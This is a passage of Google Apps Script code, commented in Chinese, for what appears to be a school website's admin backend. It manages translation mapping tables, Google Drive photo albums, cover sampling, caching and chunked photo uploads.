 *  「手動新增」是管理員自己在網頁上加的（出處標示 MAP_ADMIN_MANUAL，直到下次「同步新文字」重新計算出處為止），所以允許直接刪除（2026-10-18，使用者要求）。 */
function adminMapDelete(kind, zhList, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const cfg = mapKind_(kind);
    if (!cfg) return { success: false, error: '未知的對照表' };
    if (!Array.isArray(zhList) || zhList.length === 0) return { success: false, error: '沒有選取要刪除的列' };
    if (zhList.length > MAP_ADMIN_MAX_DELETE) return { success: false, error: '一次最多刪除 ' + MAP_ADMIN_MAX_DELETE + ' 列，請分次刪除' };
    const want = {};
    zhList.forEach(function(z) { want[cfg.norm(z)] = true; });
    const all = mapReadAll_(cfg);
    const targets = [];
    const deletable = {};   // 中文 → 第一列是否為「目前沒有使用」或「手動新增」；重複的列沿用第一列的判斷
    all.values.forEach(function(row, i) {
      const z = cfg.norm(row[all.cols.zh - 1]);
      if (!z || !Object.prototype.hasOwnProperty.call(want, z)) return;
      if (!Object.prototype.hasOwnProperty.call(deletable, z)) { const used = cfg.norm(row[all.cols.used_in - 1]); deletable[z] = used === cfg.norm(cfg.unused) || used === cfg.norm(MAP_ADMIN_MANUAL); }
      if (deletable[z]) targets.push(i + 2);
    });
    const skipped = Object.keys(deletable).filter(function(z) { return !deletable[z]; }).length;
    for (let k = targets.length - 1; k >= 0; k--) all.sh.deleteRow(targets[k]);
    if (targets.length > 0) cfg.clear();
    return { success: true, deleted: targets.length, skipped: skipped };
  } catch (err) {
    return { success: false, error: String(err) };
  }
}

/** 同步：掃描所有文字／名稱，新增尚未收錄的（不覆蓋任何英文）。 */
function adminMapSync(kind, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const cfg = mapKind_(kind);
    if (!cfg) return { success: false, error: '未知的對照表' };
    const report = kind === 'text' ? syncTextMap_() : syncNameMap_();
    return { success: true, kind: kind, report: report };
  } catch (err) {
    return { success: false, error: String(err) };
  }
}

/** 產生一小批機器翻譯草稿（網頁會連續呼叫直到完成並顯示進度）。 */
function adminTextDraft(limit, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const n = Math.min(Math.max(Math.floor(Number(limit) || MAP_ADMIN_DRAFT_BATCH), 1), MAP_ADMIN_DRAFT_BATCH);
    return { success: true, result: draftTextMap_(n) };
  } catch (err) {
    return { success: false, error: String(err) };
  }
}

/** 產生一小批機器翻譯草稿：kind 是 'text'（內容）或 'name'（名稱）。 */
function adminMapDraft(kind, limit, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    if (!mapKind_(kind)) return { success: false, error: '未知的對照表' };
    const n = Math.min(Math.max(Math.floor(Number(limit) || MAP_ADMIN_DRAFT_BATCH), 1), MAP_ADMIN_DRAFT_BATCH);
    return { success: true, kind: kind, result: draftMap_(kind, n) };
  } catch (err) {
    return { success: false, error: String(err) };
  }
}

/** 採用草稿：kind 是 'text' 或 'name'；zhList 有值只採用這些，否則採用全部「en 空白、draft 有內容」的列。 */
function adminMapAdopt(kind, zhList, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    if (!mapKind_(kind)) return { success: false, error: '未知的對照表' };
    if (zhList !== undefined && zhList !== null && !Array.isArray(zhList)) return { success: false, error: '格式錯誤' };
    if (Array.isArray(zhList) && zhList.length > MAP_ADMIN_MAX_CHANGES) return { success: false, error: '一次最多採用 ' + MAP_ADMIN_MAX_CHANGES + ' 筆' };
    return { success: true, kind: kind, adopted: adoptMapDrafts_(kind, Array.isArray(zhList) ? zhList : null) };
  } catch (err) {
    return { success: false, error: String(err) };
  }
}

/** 採用草稿：zhList 有值只採用這些，否則採用全部「en 空白、draft 有內容」的列。 */
function adminTextAdopt(zhList, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    if (zhList !== undefined && zhList !== null && !Array.isArray(zhList)) return { success: false, error: '格式錯誤' };
    if (Array.isArray(zhList) && zhList.length > MAP_ADMIN_MAX_CHANGES) return { success: false, error: '一次最多採用 ' + MAP_ADMIN_MAX_CHANGES + ' 筆' };
    return { success: true, adopted: adoptTextDrafts_(Array.isArray(zhList) ? zhList : null) };
  } catch (err) {
    return { success: false, error: String(err) };
  }
}

/** 後台頁籤用的統計與「有新文字待翻譯」提示：已收錄筆數、尚未填英文、有草稿待確認、尚未收錄的新文字。 */
function adminMapStatus(password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const out = { success: true };
    const ss = getSpreadsheet_();
    ['text', 'name'].forEach(function(kind) {
      const cfg = MAP_KINDS_[kind];
      const all = mapReadAll_(cfg);
      const inSheet = {};
      const st = { total: 0, missingEn: 0, withDraft: 0, unused: 0, pendingNew: 0 };
      all.values.forEach(function(row) {
        const z = cfg.norm(row[all.cols.zh - 1]);
        if (!z || Object.prototype.hasOwnProperty.call(inSheet, z)) return;
        inSheet[z] = true;
        st.total++;
        if (cfg.norm(row[all.cols.used_in - 1]) === cfg.norm(cfg.unused)) { st.unused++; return; }
        if (!cfg.norm(row[all.cols.en - 1])) {
          st.missingEn++;
          if (cfg.hasDraft && cfg.norm(row[all.cols.draft - 1])) st.withDraft++;
        }
      });
      let order = [];
      try {
        order = kind === 'text' ? collectTextSources_((getAppData() || {}).data).order : collectNameSources_(ss).order;
      } catch (e) {}
      order.forEach(function(z) { if (!Object.prototype.hasOwnProperty.call(inSheet, z)) st.pendingNew++; });
      out[kind] = st;
    });
    return out;
  } catch (err) {
    return { success: false, error: String(err) };
  }
}

// -------------------------------------------------------------
// 相簿封面候選（每天固定一張，由前端依日期挑選）
// -------------------------------------------------------------
const COVER_CANDIDATE_MAX = 12;                 // 每本相簿最多保留幾張候選照片
const COVER_CANDIDATES_HEADER = 'coverCandidates';

/** 列出資料夾內所有圖片（依 Drive 回傳順序）；回傳 [{ id, name }] */
function listAlbumImageEntries_(folder) {
  const out = [];
  const files = folder.getFiles();
  while (files.hasNext()) {
    const file = files.next();
    if (String(file.getMimeType()).indexOf('image/') === 0) out.push({ id: file.getId(), name: file.getName() });
  }
  return out;
}

/**
 * 純函式：從圖片清單均勻取樣至多 max 張當封面候選。
 * 先依檔名排序（檔名通常反映拍攝順序），再等距取樣，讓候選涵蓋整場活動的不同時段；
 * 結果只與清單內容有關，與 Drive 的回傳順序無關，且一定是不重複的有效 ID。
 */
function sampleCoverCandidates_(entries, max) {
  const m = (typeof max === 'number' && max > 0) ? Math.min(Math.floor(max) || 1, COVER_CANDIDATE_MAX) : COVER_CANDIDATE_MAX;   // 不是正數一律用預設值
  const seen = {};
  const list = (entries || []).filter(function(e) {
    const id = e && String(e.id || '');
    if (!id || !/^[A-Za-z0-9_-]{10,100}$/.test(id) || seen[id]) return false;
    seen[id] = true;
    return true;
  }).sort(function(a, b) {
    const an = String(a.name || ''), bn = String(b.name || '');
    return an < bn ? -1 : (an > bn ? 1 : (a.id < b.id ? -1 : 1));
  });
  if (list.length <= m) return list.map(function(e) { return e.id; });
  const step = list.length / m;
  const out = [];
  for (let i = 0; i < m; i++) out.push(list[Math.min(list.length - 1, Math.floor(i * step + step / 2))].id);
  return out;
}

/** 解析試算表儲存格內容為候選 ID 陣列；任何格式錯誤、非法 ID 一律丟棄，最多 COVER_CANDIDATE_MAX 筆 */
function parseCoverCandidates_(val) {
  let arr = [];
  if (Array.isArray(val)) arr = val;
  else if (typeof val === 'string' && val.trim()) {
    try { const p = JSON.parse(val); if (Array.isArray(p)) arr = p; } catch (e) { arr = []; }
  }
  const seen = {};
  const out = [];
  for (let i = 0; i < arr.length && out.length < COVER_CANDIDATE_MAX; i++) {
    const id = typeof arr[i] === 'string' ? arr[i].trim() : '';
    if (/^[A-Za-z0-9_-]{10,100}$/.test(id) && !seen[id]) { seen[id] = true; out.push(id); }
  }
  return out;
}

/** 確保 Albums 工作表有 coverCandidates 欄，回傳該欄的位置（從 1 起算） */
function ensureAlbumCoverColumn_(sheet) {
  const lastCol = Math.max(1, sheet.getLastColumn());
  const headers = sheet.getRange(1, 1, 1, lastCol).getValues()[0].map(function(h) { return String(h).trim(); });
  const idx = headers.indexOf(COVER_CANDIDATES_HEADER);
  if (idx > -1) return idx + 1;
  const col = lastCol + 1;
  sheet.getRange(1, col).setValue(COVER_CANDIDATES_HEADER).setFontWeight('bold').setBackground('#CCFBF1');
  return col;
}

/** 寫入某本相簿的封面候選（只改這一格，不動其他欄位）；找不到該相簿回傳 false */
function setAlbumCoverCandidates_(albumsSheet, albumId, ids) {
  const data = albumsSheet.getDataRange().getValues();
  const headers = data[0].map(function(h) { return String(h).trim(); });
  const idIdx = headers.indexOf('id');
  if (idIdx === -1) return false;
  for (let r = 1; r < data.length; r++) {
    if (String(data[r][idIdx]) === String(albumId)) {
      const col = ensureAlbumCoverColumn_(albumsSheet);
      albumsSheet.getRange(r + 1, col).setNumberFormat('@').setValue(JSON.stringify(parseCoverCandidates_(ids)));
      return true;
    }
  }
  return false;
}

/** 為 Albums 表中所有相簿（重新）建立封面候選。回傳 { updated, skipped, errors } */
function rebuildAlbumCoverCandidates_() {
  const ss = getSpreadsheet_();
  const sheet = ss ? ss.getSheetByName('Albums') : null;
  const res = { updated: 0, skipped: 0, errors: [] };
  if (!sheet) return res;
  const data = sheet.getDataRange().getValues();
  if (data.length <= 1) return res;
  const headers = data[0].map(function(h) { return String(h).trim(); });
  const idIdx = headers.indexOf('id');
  if (idIdx === -1) return res;
  for (let r = 1; r < data.length; r++) {
    const albumId = String(data[r][idIdx] || '').trim();
    if (!albumId) { res.skipped++; continue; }
    try {
      const folder = DriveApp.getFolderById(albumId);
      const ids = sampleCoverCandidates_(listAlbumImageEntries_(folder));
      if (ids.length > 0 && setAlbumCoverCandidates_(sheet, albumId, ids)) res.updated++; else res.skipped++;
    } catch (e) {
      res.errors.push(albumId + ': ' + e);
    }
  }
  clearAppDataCache_();
  return res;
}

/** 試算表選單：重建所有相簿的封面候選（只能在試算表介面由擁有者按下） */
function menuRebuildCoverCandidates() {
  const ui = SpreadsheetApp.getUi();
  const lock = LockService.getScriptLock();
  if (!lock.tryLock(30000)) { ui.alert('⚠️ 系統目前忙碌（可能有人正在上傳相簿），請稍後再試。'); return; }
  try {
    const res = rebuildAlbumCoverCandidates_();
    ui.alert('✅ 封面候選已重建\\n\\n成功：' + res.updated + ' 本\\n略過：' + res.skipped + ' 本' + (res.errors.length ? '\\n失敗：' + res.errors.length + ' 本（請查看執行記錄）' : ''));
    if (res.errors.length) console.warn('rebuildAlbumCoverCandidates_ errors: ' + res.errors.join(' | '));
  } finally {
    lock.releaseLock();
  }
}

/**
 * 取得相簿清單（整合 Google Sheets Albums 資料表與 Google Drive Albums 資料夾）
 */
function getAlbums() {
  try {
    const ss = getSpreadsheet_();
    let albumsSheet = ss ? ss.getSheetByName('Albums') : null;
    if (ss && !albumsSheet) {
      albumsSheet = ss.insertSheet('Albums');
      albumsSheet.appendRow(['id', 'category', 'title', 'folderName', 'photoCount', 'coverUrl', 'folderUrl', 'updatedAt']);
      albumsSheet.getRange(1, 1, 1, 8).setFontWeight('bold').setBackground('#CCFBF1');
    }

    // 1. 讀取 Google Sheets Albums 表既有資料
    const sheetAlbums = albumsSheet ? getSheetDataAsObjects_(albumsSheet) : [];
    const sheetAlbumMap = new Map();
    sheetAlbums.forEach(alb => {
      if (alb.id) sheetAlbumMap.set(String(alb.id), alb);
      if (alb.folderName) sheetAlbumMap.set(String(alb.folderName), alb);
    });

    // 2. 掃描 Google Drive ALBUMS_FOLDER_ID 資料夾
    const folder = DriveApp.getFolderById(ALBUMS_FOLDER_ID);
    const subFolders = folder.getFolders();
    const albumList = [];
    const driveFolderMap = new Map();

    while (subFolders.hasNext()) {
      const subFolder = subFolders.next();
      const folderName = subFolder.getName();
      const folderId = subFolder.getId();
      driveFolderMap.set(folderId, subFolder);

      // 檢查是否已在 Sheets 中
      const existing = sheetAlbumMap.get(folderId) || sheetAlbumMap.get(folderName);

      let category = existing && existing.category ? String(existing.category).trim() : '';
      let title = existing && existing.title ? String(existing.title).trim() : '';

      // 若尚未記錄或欄位為空，嘗試由 folderName 解析（移除可能的歷史日期前綴如 2026-10_）
      if (!title) {
        if (folderName.indexOf('_') > -1) {
          const parts = folderName.split('_');
          title = parts.slice(1).join('_');
        } else {
          title = folderName;
        }
      }

      // 智慧辨識預設分類
      if (!category) {
        if (title.includes('廚房') || title.includes('手作')) category = '幸福廚房';
        else if (title.includes('塗氟') || title.includes('健檢') || title.includes('檢查')) category = '健康檢查';
        else if (title.includes('親師') || title.includes('親職') || title.includes('座談') || title.includes('講座')) category = '親職活動';
        else if (title.includes('慶生') || title.includes('萬聖') || title.includes('聖誕') || title.includes('節慶')) category = '節慶活動';
        else if (title.includes('踏訪') || title.includes('戶外')) category = '戶外踏訪';
        else if (title.includes('全園')) category = '全園活動';
        else category = '班級主題';
      }

      // 計算照片數量與取得封面
      let photoCount = existing && existing.photoCount ? parseInt(existing.photoCount, 10) : 0;
      let coverUrl = existing && existing.coverUrl ? existing.coverUrl : '';

      let videoCount = existing && existing.videoCount ? parseInt(existing.videoCount, 10) || 0 : 0;

      // 若沒有 coverUrl 或 photoCount 為 0，自 Drive 讀取
      if (!coverUrl || photoCount === 0) {
        const files = subFolder.getFiles();
        let cnt = 0;
        let vcnt = 0;
        let cUrl = '';
        while (files.hasNext()) {
          const file = files.next();
          const mimeType = String(file.getMimeType() || '');
          if (mimeType.indexOf('image/') === 0) {
            cnt++;
            if (!cUrl) {
              cUrl = 'https://drive.google.com/thumbnail?id=' + file.getId() + '&sz=w600';
            }
          } else if (mimeType.indexOf('video/') === 0) {
            vcnt++;
          }
        }
        photoCount = cnt;
        videoCount = vcnt;
        if (cUrl) coverUrl = cUrl;
      }

      const albumObj = {
        id: folderId,
        category: category,
        title: title,
        folderName: folderName,
        photoCount: photoCount,
        videoCount: videoCount,
        coverUrl: coverUrl,
        coverCandidates: parseCoverCandidates_(existing && existing.coverCandidates),
        folderUrl: subFolder.getUrl(),
        updatedAt: existing && existing.updatedAt ? existing.updatedAt : subFolder.getDateCreated().toISOString()
      };

      albumList.push(albumObj);

      // 若未存在於 Sheets，自動登記一筆
      if (!existing && albumsSheet) {
        albumsSheet.appendRow([
          folderId,
          category,
          title,
          folderName,
          photoCount,
          coverUrl,
          subFolder.getUrl(),
          new Date().toISOString()
        ]);
        if (videoCount > 0) {
          try { albumsSheet.getRange(albumsSheet.getLastRow(), ensureAlbumsVideoCountColumn_(albumsSheet)).setValue(videoCount); } catch (e) {}
        }
      }
    }

    // 同時加入在 sheet 中記錄但可能不在 Drive 或為外部連結之相簿 (若有)
    sheetAlbums.forEach(sAlb => {
      if (sAlb.id && !driveFolderMap.has(String(sAlb.id))) {
        albumList.push({
          id: sAlb.id,
          category: sAlb.category || '班級主題',
          title: sAlb.title || sAlb.folderName || '活動相簿',
          folderName: sAlb.folderName || sAlb.title,
          photoCount: parseInt(sAlb.photoCount || 0, 10),
          videoCount: parseInt(sAlb.videoCount || 0, 10) || 0,
          coverUrl: sAlb.coverUrl || '',
          coverCandidates: parseCoverCandidates_(sAlb.coverCandidates),
          folderUrl: sAlb.folderUrl || '',
          updatedAt: sAlb.updatedAt || ''
        });
      }
    });

    // 依更新時間由新到舊排序
    albumList.sort((a, b) => {
      const dateA = a.updatedAt || '';
      const dateB = b.updatedAt || '';
      if (dateA !== dateB) return dateB.localeCompare(dateA);
      return (a.title || '').localeCompare(b.title || '');
    });

    return {
      success: true,
      albums: albumList
    };
  } catch (err) {
    return {
      success: false,
      error: '讀取活動相簿時發生錯誤: ' + err.toString(),
      albums: []
    };
  }
}

/**
 * 取得特定相簿內的所有相片
 */
const ALBUM_LIST_VERSION = 2;           // 相簿清單格式版本：2＝含影片（v:1）並依建立時間排序；舊快取（沒有 v）視為過期、自動重建
const ALBUM_PHOTOS_TTL_SEC = 3600;      // 相簿照片清單快取 1 小時（寫入時會清除；預熱觸發器會補建）
const ALBUM_PHOTOS_CACHE_MAX = 90000;  // CacheService 單筆上限 100KB，超過就不快取（仍可正常回傳）

/**
 * 安全性：getAlbumPhotos 是公開匿名入口，只能列出「已登記在 Albums 工作表」的相簿資料夾。
 * 否則任何人只要拿到某個 Drive 資料夾 ID，就能請本帳號代為列出該資料夾的檔案。
 * 先查 getAppData 快取（命中時不碰試算表），查不到再讀 Albums 工作表（剛新增的相簿）；任何錯誤一律視為不允許。
 */
function isRegisteredAlbumId_(id) {
  try {
    const cached = appDataCacheGet_();
    if (cached) {
      const albums = (cached.data || {}).albums || [];
      if (albums.some(function(a) { return a && String(a.id).trim() === id; })) return true;
    }
  } catch (e) {}
  try {
    const ss = getSpreadsheet_();
    const sheet = ss && ss.getSheetByName('Albums');
    if (!sheet) return false;
    return getSheetDataAsObjects_(sheet).some(function(r) { return String(r.id || '').trim() === id; });
  } catch (e) {
    return false;
  }
}

// 檔案建立時間（毫秒）；讀不到就當 0（排最前面，之後仍會用檔名排序）
function albumFileTime_(file) {
  try {
    const d = file.getDateCreated();
    const t = d && d.getTime ? d.getTime() : Number(d);
    return isFinite(t) ? t : 0;
  } catch (e) {
    return 0;
  }
}

// 檔名自然比較（不分大小寫、數字依大小：IMG_2 在 IMG_10 前）；回傳 -1／0／1
function albumNameCompare_(na, nb) {
  na = String(na || '').toLowerCase(); nb = String(nb || '').toLowerCase();
  if (na === nb) return 0;
  const m = na.split(/(\d+)/), n = nb.split(/(\d+)/);
  for (let i = 0; i < Math.min(m.length, n.length); i++) {
    if (m[i] === n[i]) continue;
    if (i % 2 === 1) { const x = Number(m[i]), y = Number(n[i]); if (x !== y) return x < y ? -1 : 1; }
    return m[i] < n[i] ? -1 : 1;
  }
  return m.length === n.length ? 0 : (m.length < n.length ? -1 : 1);
}

// 手機相機檔名：IMG_1234.jpeg／IMG_E1234.jpg（iPhone 編輯過的版本）／IMG_1234.MOV；回傳數字，不符合回傳 null
function albumCameraNumber_(name) {
  const m = /^IMG_E?(\d+)\.[A-Za-z0-9]+$/i.exec(String(name || ''));
  return m ? Number(m[1]) : null;
}

// 相簿項目排序（就地排序並回傳）：
// 1. 整本相簿的檔名都是手機相機檔名（IMG_數字）：依檔名裡的數字由小到大（＝拍攝順序；照片與影片共用同一組編號，混排也正確），相同再比檔名。
//    原因：照片若是從網站上傳，「上傳時間」是各檔上傳的先後、與拍攝順序無關；直接丟進 Drive 時則是各檔上傳完成的先後。
// 2. 否則（例如檔名是亂碼 UUID）：依建立時間（_t，毫秒，＝上傳到 Drive 的時間）由舊到新，相同再依檔名。
// 兩種情況最後都以 id 保持穩定。
function sortAlbumItems_(items) {
  const allCamera = items.length > 0 && items.every(function(it) { return albumCameraNumber_(it.name) !== null; });
  return items.sort(function(a, b) {
    if (allCamera) {
      const xa = albumCameraNumber_(a.name), xb = albumCameraNumber_(b.name);
      if (xa !== xb) return xa < xb ? -1 : 1;
    } else {
      const ta = Number(a._t) || 0, tb = Number(b._t) || 0;
      if (ta !== tb) return ta < tb ? -1 : 1;
    }
    const c = albumNameCompare_(a.name, b.name);
    if (c !== 0) return c;
    const ia = String(a.id || ''), ib = String(b.id || '');
    return ia < ib ? -1 : (ia > ib ? 1 : 0);
  });
}

// 確保 Albums 工作表有 videoCount 欄位（影片數，封面顯示用）；沒有就加在最右邊。回傳該欄的欄號（1 起算）。
function ensureAlbumsVideoCountColumn_(sheet) {
  const lastCol = Math.max(sheet.getLastColumn(), 1);
  const headers = sheet.getRange(1, 1, 1, lastCol).getValues()[0].map(function(h) { return String(h).trim(); });
  const idx = headers.indexOf('videoCount');
  if (idx > -1) return idx + 1;
  const col = lastCol + 1;
  sheet.getRange(1, col).setValue('videoCount').setFontWeight('bold').setBackground('#CCFBF1');
  return col;
}

/**
 * 管理員專用：重新計算「一本」相簿的照片數與影片數，寫回 Albums 工作表（photoCount、videoCount）。
 * 為什麼需要：封面的張數是存在試算表裡的數字，只有「經網站上傳／刪除」或數字為 0 時才會更新；老師直接把檔案放進 Drive 資料夾就不會變。
 * 前端在管理員按「重新整理」後，逐本呼叫（單本現場列出 Drive 約數秒～十幾秒，一次全部會逾時）。
 * 只處理「已登記在 Albums 工作表」的相簿；不改 updatedAt（它決定 NEW 標籤）、不改封面。會清掉該相簿的清單快取。
 */
function recountAlbum(albumId, password) {
  if (!checkPassword(password)) return authFail_();
  const id = String(albumId || '').trim();
  if (!/^[A-Za-z0-9_-]{10,100}$/.test(id)) return { success: false, error: '相簿編號不正確' };
  try {
    const ss = getSpreadsheet_();
    const sheet = ss && ss.getSheetByName('Albums');
    if (!sheet) return { success: false, error: '找不到 Albums 工作表' };
    const data = sheet.getDataRange().getValues();
    const headers = (data[0] || []).map(function(h) { return String(h).trim(); });
    const idCol = headers.indexOf('id'), countCol = headers.indexOf('photoCount');
    if (idCol < 0 || countCol < 0) return { success: false, error: 'Albums 工作表缺少 id 或 photoCount 欄位' };
    let row = -1;
    for (let r = 1; r < data.length; r++) {
      if (String(data[r][idCol]).trim() === id) { row = r + 1; break; }
    }
    if (row < 0) return { success: false, error: '這本相簿尚未登記' };

    const files = DriveApp.getFolderById(id).getFiles();
    let photos = 0, videos = 0;
    while (files.hasNext()) {
      const mime = String(files.next().getMimeType() || '');
      if (mime.indexOf('image/') === 0) photos++;
      else if (mime.indexOf('video/') === 0) videos++;
    }
    const oldPhotos = parseInt(data[row - 1][countCol], 10) || 0;
    const vCol = ensureAlbumsVideoCountColumn_(sheet);
    const oldVideos = parseInt(data[row - 1][vCol - 1], 10) || 0;
    sheet.getRange(row, countCol + 1).setValue(photos);
    sheet.getRange(row, vCol).setValue(videos);
    try { CacheService.getScriptCache().remove('albph_' + id); } catch (e) {}
    return { success: true, photoCount: photos, videoCount: videos, changed: oldPhotos !== photos || oldVideos !== videos };
  } catch (err) {
    return { success: false, error: String(err) };
  }
}

/**
 * 管理員專用：清除所有相簿照片清單的快取（老師直接把檔案放進 Drive 資料夾後，按後台「重新整理相簿」立即看到，不必等快取到期）。
 * 只清相簿清單（albph_*），不動 getAppData 等其他快取，所以不會讓其他頁面變慢。需要有效的登入 token。
 */
function clearAlbumListCache(password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const cache = CacheService.getScriptCache();
    let ids = [];
    try { ids = JSON.parse(cache.get('albph_keys') || '[]'); } catch (e) {}
    if (ids.length) cache.removeAll(ids.map(function(id) { return 'albph_' + id; }));
    cache.remove('albph_keys');
    return { success: true, cleared: ids.length };
  } catch (err) {
    return { success: false, error: String(err) };
  }
}

function getAlbumPhotos(albumFolderId) {
  const idStr = String(albumFolderId || '').trim();
  const cacheKey = /^[A-Za-z0-9_-]{10,100}$/.test(idStr) ? 'albph_' + idStr : null;
  if (cacheKey) {
    try {
      const hit = CacheService.getScriptCache().get(cacheKey);
      if (hit) {
        const parsed = JSON.parse(hit); // 只有通過下面登記檢查的相簿才會進快取
        if (parsed && parsed.v === ALBUM_LIST_VERSION) return parsed; // 舊格式（沒有影片、沒排序）的快取直接略過、重建
      }
    } catch (e) {}
  }
  if (!cacheKey || !isRegisteredAlbumId_(idStr)) {
    return { success: false, error: '找不到相簿', photos: [] };
  }
  albumFolderId = idStr;
  try {
    const folder = DriveApp.getFolderById(albumFolderId);
    const files = folder.getFiles();
    const photos = [];

    // 只回傳 id／name／size（網址由前端用 id 組出；470 張相簿回應由約 227KB 縮到約 45KB，也才放得進快取）。
    // 照片與影片混在同一份清單：影片多一個 v:1；順序由後端依「檔案建立時間（上傳到 Drive 的時間）」排好，時間相同再比檔名，
    // 建立時間只用來排序、不放進回應（省空間）。
    while (files.hasNext()) {
      const file = files.next();
      const mime = String(file.getMimeType() || '');
      const isImg = mime.indexOf('image/') === 0, isVid = mime.indexOf('video/') === 0;
      if (isImg || isVid) {
        const item = {
          id: file.getId(),
          name: file.getName(),
          size: file.getSize(),
          _t: albumFileTime_(file)
        };
        if (isVid) item.v = 1;
        photos.push(item);
      }
    }
    sortAlbumItems_(photos);
    photos.forEach(function(it) { delete it._t; });

    const result = {
      success: true,
      v: ALBUM_LIST_VERSION,
      folderName: folder.getName(),
      photos: photos
    };
    if (cacheKey) {
      try {
        const js = JSON.stringify(result);
        if (js.length <= ALBUM_PHOTOS_CACHE_MAX) {
          const cache = CacheService.getScriptCache();
          cache.put(cacheKey, js, ALBUM_PHOTOS_TTL_SEC);
          let keys = [];
          try { keys = JSON.parse(cache.get('albph_keys') || '[]'); } catch (e) {}
          if (keys.indexOf(albumFolderId) === -1 && keys.length < 100) {
            keys.push(albumFolderId);
            cache.put('albph_keys', JSON.stringify(keys), 21600);
          }
        }
      } catch (e) {}
    }
    return result;
  } catch (err) {
    return {
      success: false,
      error: err.toString(),
      photos: []
    };
  }
}

/**
 * 預熱相簿照片清單：每次最多補建 maxBuild 本「目前沒有快取」的相簿，避免單次執行過久。
 */
function warmAlbumPhotos_(maxBuild) {
  const cache = CacheService.getScriptCache();
  let albums = [];
  try {
    const cached = appDataCacheGet_();
    if (cached) albums = (cached.data || {}).albums || [];
  } catch (e) {}
  let built = 0;
  for (let i = 0; i < albums.length && built < maxBuild; i++) {
    const id = albums[i] && albums[i].id;
    if (!id || !/^[A-Za-z0-9_-]{10,100}$/.test(String(id))) continue;
    if (cache.get('albph_' + id)) continue;
    getAlbumPhotos(id);
    built++;
  }
  return built;
}

/**
 * 建立相簿第一步：初始化相簿 Google Drive 資料夾並登記至 Google Sheets Albums 表
 * 支援 (category, title, password) 或 postData 物件傳遞
 */
function initAlbumUpload(param1, param2, param3) {
  let category, title, password;

  if (typeof param1 === 'object' && param1 !== null) {
    category = param1.category;
    title = param1.title;
    password = param1.password || param2;
  } else {
    category = param1;
    title = param2;
    password = param3;
  }

  if (!checkPassword(password)) {
    return authFail_();
  }

  try {
    category = String(category || '班級主題').trim();
    title = String(title || '').trim();

    if (!title) {
      return { success: false, error: '請提供活動主題名稱！' };
    }

    const folderName = title;
    const rootFolder = DriveApp.getFolderById(ALBUMS_FOLDER_ID);

    // 尋找是否已有同名子資料夾，若無則新建
    let targetFolder;
    const subFolders = rootFolder.getFoldersByName(folderName);
    if (subFolders.hasNext()) {
      targetFolder = subFolders.next();
    } else {
      targetFolder = rootFolder.createFolder(folderName);
      try {
        targetFolder.setSharing(DriveApp.Access.ANYONE_WITH_LINK, DriveApp.Permission.VIEW);
      } catch (e) {
        console.warn('Set sharing error: ' + e);
      }
    }

    const folderId = targetFolder.getId();
    const folderUrl = targetFolder.getUrl();

    // 立即登記至 Google Sheets Albums 表
    const ss = getSpreadsheet_();
    let existingCount = 0;
    let existingCover = '';
    if (ss) {
      let albumsSheet = ss.getSheetByName('Albums');
      if (!albumsSheet) {
        albumsSheet = ss.insertSheet('Albums');
        albumsSheet.appendRow(['id', 'category', 'title', 'folderName', 'photoCount', 'coverUrl', 'folderUrl', 'updatedAt']);
        albumsSheet.getRange(1, 1, 1, 8).setFontWeight('bold').setBackground('#CCFBF1');
      }

      const data = albumsSheet.getDataRange().getValues();
      const headers = data[0].map(h => String(h).trim());
      const idIdx = headers.indexOf('id');
      const folderNameIdx = headers.indexOf('folderName');

      let targetRow = -1;
      for (let r = 1; r < data.length; r++) {
        if ((idIdx > -1 && String(data[r][idIdx]) === folderId) || 
            (folderNameIdx > -1 && String(data[r][folderNameIdx]) === folderName)) {
          targetRow = r + 1;
          const countCol = headers.indexOf('photoCount');
          const coverCol = headers.indexOf('coverUrl');
          if (countCol > -1) existingCount = parseInt(data[r][countCol] || 0, 10);
          if (coverCol > -1) existingCover = String(data[r][coverCol] || '');
          break;
        }
      }

      const nowIso = new Date().toISOString();
      const rowData = {
        id: folderId,
        category: category,
        title: title,
        folderName: folderName,
        photoCount: existingCount,
        coverUrl: existingCover,
        folderUrl: folderUrl,
        updatedAt: nowIso
      };

      if (targetRow > -1) {
        headers.forEach((h, c) => {
          if (rowData[h] !== undefined) {
            albumsSheet.getRange(targetRow, c + 1).setValue(rowData[h]);
          }
        });
      } else {
        const newRow = headers.map(h => rowData[h] !== undefined ? rowData[h] : '');
        albumsSheet.appendRow(newRow);
      }
    }

    clearAppDataCache_();

    return {
      success: true,
      albumId: folderId,
      folderName: folderName,
      folderUrl: folderUrl,
      message: '相簿資料夾已成功建立並登記至試算表！'
    };
  } catch (err) {
    return {
      success: false,
      error: '初始化相簿失敗: ' + err.toString()
    };
  }
}

/**
 * 分批上傳相片區塊（每個 Chunk 約 2~4 張照片，防止超時與記憶體耗盡）
 */
function uploadPhotosChunk(param1, param2, param3, param4) {
  let albumId, files, isLastChunk, password;

  if (typeof param1 === 'object' && param1 !== null) {
    albumId = param1.albumId;
    files = param1.files;
    isLastChunk = param1.isLastChunk;
    password = param1.password || param2;
  } else {
    albumId = param1;
    files = param2;
    isLastChunk = param3;
    password = param4;
  }

  if (!checkPassword(password)) {
    return authFail_();
  }

  try {
    if (!albumId) {
      return { success: false, error: '缺少相簿編號！' };
    }
    if (!files || files.length === 0) {
      return { success: true, savedCount: 0 };
    }

    const targetFolder = DriveApp.getFolderById(albumId);
    let firstCoverUrl = '';
    let savedCount = 0;

    for (let i = 0; i < files.length; i++) {
      const f = files[i];
      const decodedBytes = Utilities.base64Decode(f.base64);
      const filename = f.name || ('photo_' + Utilities.formatDate(new Date(), 'GMT+8', 'yyyyMMdd_HHmmss') + '_' + (i + 1) + '.jpg');
      const blob = Utilities.newBlob(decodedBytes, f.mimeType || 'image/jpeg', filename);
      const newFile = targetFolder.createFile(blob);
      try {
        newFile.setSharing(DriveApp.Access.ANYONE_WITH_LINK, DriveApp.Permission.VIEW);
      } catch (e) {}

      if (!firstCoverUrl) {
        firstCoverUrl = 'https://drive.google.com/thumbnail?id=' + newFile.getId() + '&sz=w600';
      }
      savedCount++;
    }

    // 更新 Albums 試算表
    let currentTotal = 0;
    const ss = getSpreadsheet_();
    if (ss) {
      const albumsSheet = ss.getSheetByName('Albums');
